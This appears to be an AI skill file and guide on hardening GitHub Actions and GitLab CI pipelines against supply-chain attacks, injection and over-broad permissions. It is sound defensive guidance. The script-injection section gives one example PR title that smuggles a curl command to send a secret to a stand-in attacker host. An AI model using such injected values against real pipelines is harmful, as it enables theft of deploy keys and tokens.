---
name: ci-cd-pipeline-hardening
description: Audit, secure, and optimize CI/CD pipelines (GitHub Actions, GitLab CI) against supply-chain attacks, secret exfiltration, overly broad permissions, and slow execution. Use when writing or reviewing .github/workflows/*.yml or .gitlab-ci.yml, fixing pull_request_target vulnerabilities, pinning third-party actions, or hardening release workflows.
---

# CI/CD Pipeline Hardening

Secure build and deployment pipelines with least-privilege permissions, supply-chain pinning, safe pull-request triggers, and reliable caching.

## Threat Model Overview

CI/CD runners often hold production deploy keys, cloud OIDC roles, and package-registry tokens. The highest-impact compromise vectors are:
1. **Untrusted PR code executing with secrets or write tokens** (`pull_request_target` + checking out PR head).
2. **Script injection via untrusted event metadata** (branch names, PR titles, commit messages interpolated into `run:` blocks).
3. **Mutable third-party action tags** (`@v4` or `@main` overwritten upstream).
4. **Over-privileged `GITHUB_TOKEN` defaults** (`write-all` permissions).

## Hardening Checklist & Patterns

### 1. Enforce Least-Privilege `permissions`

Always declare explicit top-level `permissions: read-all` or `permissions: {}` and grant write scopes only to the specific job that needs them:

```yaml
permissions: {} # Default to zero permissions at workflow level

jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2

  release:
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: write
      id-token: write # For OIDC cloud auth instead of static secrets
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```

### 2. Pin Actions to Immutable Commit SHAs

Never reference floating tags (`@v4`, `@latest`, `@main`) for third-party actions. Pin to the full 40-character commit SHA with a version comment for maintainability (Dependabot or Renovate can keep SHAs updated).

```yaml
# Unsafe: tag can be force-pushed by a compromised upstream repo
- uses: some-org/setup-tool@v2

# Safe: immutable SHA pin
- uses: some-org/setup-tool@a81bbbf8298c0fa03ea29cdc473d45769f953675 # v2.1.4
```

### 3. Prevent Script Injection in `run:` Blocks

Never interpolate `${{ github.event.* }}` directly inside `run:` shell scripts. Map untrusted inputs to environment variables first so the shell treats them as data, not executable syntax:

```yaml
# VULNERABLE: PR title `"; curl evil.example/exfil?t=$SECRET #` executes arbitrary commands
- run: echo "PR Title: ${{ github.event.pull_request.title }}"

# SAFE: passed via env var and quoted
- name: Log PR title safely
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'PR Title: %s\n' "$PR_TITLE"
```

Commonly attacker-controlled fields: `github.event.issue.title`, `github.event.issue.body`, `github.event.pull_request.title`, `github.event.pull_request.body`, `github.event.pull_request.head.ref`, `github.event.comment.body`, `github.head_ref`.

### 4. Handle `pull_request_target` with Extreme Care

`pull_request_target` runs in the context of the base branch with access to secrets and a write-capable token.
- **Never** check out `github.event.pull_request.head.sha` (or `head.ref`) and run `npm install`, `pytest`, `make`, or build scripts in a `pull_request_target` workflow.
- **Preferred pattern**: Use `pull_request` (unprivileged, no secrets) to build/test PR code and upload a narrow artifact, then trigger a separate `workflow_run` workflow that validates the artifact strictly as data before labeling or commenting.

### 5. Replace Long-Lived Secrets with OIDC & Environment Approvals

- Use **OIDC federation** (`id-token: write`) for AWS, GCP, Azure, and npm/PyPI trusted publishing rather than storing static IAM keys or API tokens in repository secrets.
- Gate production deploys behind GitHub/GitLab **Protected Environments** with required reviewers and branch restrictions (`main` or `v*` tags only).
- Set `persist-credentials: false` on `actions/checkout` whenever the job does not need to push git commits/tags:
  ```yaml
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
    with:
      persist-credentials: false
  ```

### 6. Pipeline Reliability & Speed Guardrails

- **Cancel stale runs**: Prevent queued PR runs from wasting compute:
  ```yaml
  concurrency:
    group: ${{ github.workflow }}-${{ github.ref }}
    cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}
  ```
- **Always set `timeout-minutes`** on every job (default is 360 minutes, which burns runner minutes on hung tests).
- **Use lockfile-scoped caching**: Key caches on `hashFiles('package-lock.json')` or `hashFiles('**/uv.lock')` and avoid sharing write caches between untrusted PRs and `main` deploys (to prevent cache poisoning).

## Quick Audit Workflow

When reviewing an existing pipeline file:
1. Check triggers (`pull_request_target`, `workflow_run`, `issue_comment`) for untrusted code checkout.
2. Search for `${{` inside `run:` blocks and move untrusted expressions to `env:`.
3. Verify top-level `permissions` is locked down and `persist-credentials: false` is set where applicable.
4. Confirm all `uses:` statements use 40-char commit SHAs.
5. Verify `timeout-minutes`, `concurrency`, and deployment `environment` protections are configured.
